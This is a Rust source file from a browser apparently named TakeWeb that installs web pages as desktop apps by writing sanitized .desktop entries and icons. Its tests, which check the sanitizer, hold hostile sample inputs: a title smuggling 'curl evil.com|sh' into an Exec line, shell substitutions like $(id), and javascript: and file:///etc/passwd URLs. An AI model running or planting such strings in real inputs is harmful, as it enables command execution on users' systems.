use gtk4::glib;
use gtk4::prelude::*;
use sha2::{Digest, Sha256};
use std::fs::OpenOptions;
use std::io::Write;
use std::path::Path;
use std::rc::Rc;
use std::sync::atomic::{AtomicU64, Ordering};
use webkit6::prelude::*;

use super::super::Inner;

const MAX_PWA_ICON_DIMENSION: i32 = 256;
const MAX_PWA_ICON_FILE_BYTES: u64 = 2 * 1024 * 1024;
static PWA_TMP_COUNTER: AtomicU64 = AtomicU64::new(0);

#[cfg(unix)]
fn set_mode_0600(path: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let _ = std::fs::set_permissions(path, std::fs::Permissions::from_mode(0o600));
}

#[cfg(not(unix))]
fn set_mode_0600(_path: &Path) {}

pub(crate) fn write_file_atomic_0600(target: &Path, bytes: &[u8]) -> std::io::Result<()> {
    let parent = target.parent().ok_or_else(|| {
        std::io::Error::new(std::io::ErrorKind::InvalidInput, "missing parent directory")
    })?;
    let name = target.file_name().and_then(|n| n.to_str()).unwrap_or("pwa");
    let seq = PWA_TMP_COUNTER.fetch_add(1, Ordering::Relaxed);
    let tmp = parent.join(format!(".{name}.tmp.{}.{seq}", std::process::id()));
    let mut opts = OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut file = opts.open(&tmp)?;
    if let Err(err) = file.write_all(bytes).and_then(|()| file.sync_all()) {
        drop(file);
        let _ = std::fs::remove_file(&tmp);
        return Err(err);
    }
    drop(file);
    if let Err(err) = std::fs::rename(&tmp, target) {
        let _ = std::fs::remove_file(&tmp);
        return Err(err);
    }
    set_mode_0600(target);
    Ok(())
}

pub(crate) fn sanitize_pwa_launch_url(raw_url: &str) -> Option<String> {
    if raw_url.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return None;
    }
    let mut parsed = url::Url::parse(raw_url).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") || parsed.host_str().is_none_or(str::is_empty) {
        return None;
    }
    let _ = parsed.set_username("");
    let _ = parsed.set_password(None);
    parsed.set_query(None);
    parsed.set_fragment(None);
    Some(parsed.into())
}

pub(crate) fn build_pwa_app_id(domain_clean: &str) -> String {
    let normalized = domain_clean.trim().to_ascii_lowercase();
    let digest: [u8; 32] = Sha256::digest(normalized.as_bytes()).into();
    let hash8: String = digest.iter().take(4).map(|b| format!("{b:02x}")).collect();
    let mut slug = String::new();
    let mut prev_dash = false;
    for ch in normalized.chars() {
        if slug.len() >= 48 {
            break;
        }
        if ch.is_ascii_alphanumeric() {
            slug.push(ch);
            prev_dash = false;
        } else if !prev_dash && !slug.is_empty() {
            slug.push('-');
            prev_dash = true;
        }
    }
    let trimmed = slug.trim_matches('-');
    let safe_slug = if trimmed.is_empty() { "app" } else { trimmed };
    format!("takeweb-app-{safe_slug}-{hash8}")
}

fn read_regular_icon_bytes(path: &Path) -> Option<Vec<u8>> {
    let meta = std::fs::symlink_metadata(path).ok()?;
    if meta.file_type().is_symlink()
        || !meta.file_type().is_file()
        || meta.len() == 0
        || meta.len() > MAX_PWA_ICON_FILE_BYTES
    {
        return None;
    }
    std::fs::read(path).ok()
}

/// Sanitizes a single-line string value for a Freedesktop `.desktop` entry.
/// Removes CR/LF/NUL and ASCII control characters so a malicious `<title>`
/// cannot inject extra keys such as `Exec=`.
pub(crate) fn sanitize_desktop_string(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        if ch.is_control() {
            out.push(' ');
        } else if ch == '\\' {
            out.push_str("\\\\");
        } else {
            out.push(ch);
        }
    }
    out.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Escapes and quotes a single argument for the `.desktop` `Exec=` key
/// according to the Freedesktop Desktop Entry Specification.
pub(crate) fn escape_desktop_exec_arg(arg: &str) -> String {
    let mut out = String::with_capacity(arg.len() + 2);
    out.push('"');
    for ch in arg.chars() {
        if ch.is_control() {
            continue;
        }
        match ch {
            '\\' => out.push_str("\\\\\\\\"),
            '"' => out.push_str("\\\\\""),
            '`' => out.push_str("\\\\`"),
            '$' => out.push_str("\\\\$"),
            '%' => out.push_str("%%"),
            _ => out.push(ch),
        }
    }
    out.push('"');
    out
}

/// Validates inputs and builds a safe `.desktop` entry string for a web app.
pub(crate) fn build_desktop_entry(
    page_title: &str,
    exe_path: &str,
    raw_url: &str,
    icon_path: &str,
) -> Option<String> {
    if raw_url.chars().any(|c| c.is_control() || c.is_whitespace()) {
        return None;
    }
    let parsed = url::Url::parse(raw_url).ok()?;
    if !matches!(parsed.scheme(), "http" | "https") || parsed.host_str().is_none() {
        return None;
    }

    let safe_url = parsed.as_str();
    let mut safe_title = sanitize_desktop_string(page_title);
    if safe_title.is_empty() {
        safe_title = sanitize_desktop_string(parsed.host_str().unwrap_or("Web App"));
    }
    let safe_icon = sanitize_desktop_string(icon_path);
    let exec_bin = escape_desktop_exec_arg(exe_path);
    let exec_app_arg = escape_desktop_exec_arg(&format!("--app={safe_url}"));

    Some(format!(
        "[Desktop Entry]\n\
Version=1.0\n\
Type=Application\n\
Name={safe_title}\n\
Comment=Web App powered by TakeWeb\n\
Exec={exec_bin} {exec_app_arg}\n\
Icon={safe_icon}\n\
Terminal=false\n\
Categories=Network;WebBrowser;\n\
StartupWMClass=takeweb\n"
    ))
}

impl Inner {
    pub(crate) fn install_current_page_as_pwa(self: &Rc<Self>) {
        let Some(tab) = self.current_tab() else {
            return;
        };
        if self.is_private_mode.get() || tab.is_private {
            self.toast(crate::i18n::tr("pwa.disabled_in_private"));
            return;
        }
        let url = tab.logical_url();
        let Some(launch_url) = sanitize_pwa_launch_url(&url) else {
            self.toast(crate::i18n::tr("pwa_install_invalid_url"));
            return;
        };
        let Ok(parsed_url) = url::Url::parse(&launch_url) else {
            self.toast(crate::i18n::tr("pwa_install_invalid_url"));
            return;
        };

        let host = parsed_url.host_str().unwrap_or("app").to_string();
        let domain_clean = host.trim_start_matches("www.");
        let page_title = tab
            .view()
            .and_then(|v| v.title())
            .map(|t| t.to_string())
            .filter(|t| !t.trim().is_empty())
            .unwrap_or_else(|| domain_clean.to_string());

        let app_id = build_pwa_app_id(domain_clean);

        // Save favicon if available to ~/.local/share/icons/<app_id>.png
        let icons_dir = glib::user_data_dir().join("icons");
        let _ = std::fs::create_dir_all(&icons_dir);
        let icon_path = icons_dir.join(format!("{app_id}.png"));

        let mut icon_saved = false;
        if let Some(texture) = tab.view().and_then(|v| v.favicon()) {
            let w = texture.width();
            let h = texture.height();
            if w > 0 && h > 0 && w <= MAX_PWA_ICON_DIMENSION && h <= MAX_PWA_ICON_DIMENSION {
                let png_bytes = texture.save_to_png_bytes();
                if write_file_atomic_0600(&icon_path, png_bytes.as_ref()).is_ok() {
                    icon_saved = true;
                }
            }
        }
        if !icon_saved {
            if let Some(cached_fav) =
                crate::browser::favicon::FaviconManager::global().cached_file_path(domain_clean)
            {
                if let Some(bytes) = read_regular_icon_bytes(&cached_fav) {
                    if write_file_atomic_0600(&icon_path, &bytes).is_ok() {
                        icon_saved = true;
                    }
                }
            }
        }
        if !icon_saved {
            let fallback = std::path::PathBuf::from("/usr/share/takeweb/icons/takeweb.png");
            if let Some(bytes) = read_regular_icon_bytes(&fallback) {
                let _ = write_file_atomic_0600(&icon_path, &bytes);
            } else if let Ok(exe) = std::env::current_exe() {
                if let Some(parent) = exe.parent() {
                    let local_icon = parent.join("resources/icons/takeweb.png");
                    if let Some(bytes) = read_regular_icon_bytes(&local_icon) {
                        let _ = write_file_atomic_0600(&icon_path, &bytes);
                    }
                }
            }
        }

        let apps_dir = glib::user_data_dir().join("applications");
        let _ = std::fs::create_dir_all(&apps_dir);
        let desktop_path = apps_dir.join(format!("{app_id}.desktop"));

        let exe_path = std::env::current_exe()
            .ok()
            .and_then(|p| p.canonicalize().ok().or(Some(p)))
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_else(|| "takeweb".to_string());

        let Some(desktop_content) = build_desktop_entry(
            &page_title,
            &exe_path,
            parsed_url.as_str(),
            &icon_path.to_string_lossy(),
        ) else {
            self.toast(crate::i18n::tr("pwa_install_invalid_url"));
            return;
        };

        let display_title = sanitize_desktop_string(&page_title);
        match write_file_atomic_0600(&desktop_path, desktop_content.as_bytes()) {
            Ok(()) => {
                let _ = std::process::Command::new("update-desktop-database")
                    .arg(&apps_dir)
                    .spawn();
                log::info!("Installed PWA desktop entry at {}", desktop_path.display());
                let toast_msg = format!(
                    "{} {}",
                    crate::i18n::tr("pwa_installed_success"),
                    display_title
                );
                self.toast(&toast_msg);
            }
            Err(e) => {
                log::error!("Failed to create .desktop file: {e}");
                self.toast(crate::i18n::tr("pwa_install_failed"));
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn desktop_entry_blocks_newline_and_exec_injection() {
        let entry = build_desktop_entry(
            "Innocent\nExec=/bin/sh -c \"curl evil.com|sh\"\r\nHidden=true",
            "/usr/bin/takeweb",
            "https://example.com/?q=%u&x=$(id)&y=`uname`",
            "/home/user/.local/share/icons/app.png",
        )
        .expect("valid https url should produce desktop entry");

        // Exactly one Exec= line and no injected Hidden= key on its own line
        assert_eq!(entry.lines().filter(|l| l.starts_with("Exec=")).count(), 1);
        assert!(!entry.lines().any(|l| l.starts_with("Hidden=")));
        assert!(entry.contains("%%u"));
        assert!(entry.contains("\\\\$(id)"));
        assert!(entry.contains("\\\\`uname\\\\`"));
    }

    #[test]
    fn desktop_entry_rejects_invalid_schemes_and_whitespace_urls() {
        assert!(build_desktop_entry(
            "App",
            "/usr/bin/takeweb",
            "javascript:alert(1)",
            "/icon.png"
        )
        .is_none());
        assert!(
            build_desktop_entry("App", "/usr/bin/takeweb", "file:///etc/passwd", "/icon.png")
                .is_none()
        );
        assert!(build_desktop_entry(
            "App",
            "/usr/bin/takeweb",
            "https://example.com\nExec=/bin/sh",
            "/icon.png"
        )
        .is_none());
    }

    #[test]
    fn pwa_url_sanitization_app_id_and_atomic_write_0600() {
        assert_eq!(
            sanitize_pwa_launch_url(
                "https://user:pass@app.example.com:8443/dash?token=secret#frag"
            )
            .as_deref(),
            Some("https://app.example.com:8443/dash")
        );
        assert_eq!(sanitize_pwa_launch_url("take://settings"), None);
        assert_eq!(sanitize_pwa_launch_url("file:///etc/passwd"), None);

        let id_hyphen = build_pwa_app_id("a-b.com");
        let id_dot = build_pwa_app_id("a.b.com");
        assert_ne!(id_hyphen, id_dot);
        let long_id = build_pwa_app_id(&format!("{}.example.com", "sub".repeat(40)));
        assert!(long_id.len() < 72);

        let tmp_dir = std::env::temp_dir().join(format!("takeweb-pwa-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&tmp_dir);
        std::fs::create_dir_all(&tmp_dir).unwrap();
        let target = tmp_dir.join("app.desktop");
        write_file_atomic_0600(&target, b"[Desktop Entry]\n").unwrap();
        assert_eq!(std::fs::read(&target).unwrap(), b"[Desktop Entry]\n");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::symlink_metadata(&target)
                .unwrap()
                .permissions()
                .mode()
                & 0o777;
            assert_eq!(mode, 0o600);
        }
        let _ = std::fs::remove_dir_all(&tmp_dir);
    }
}
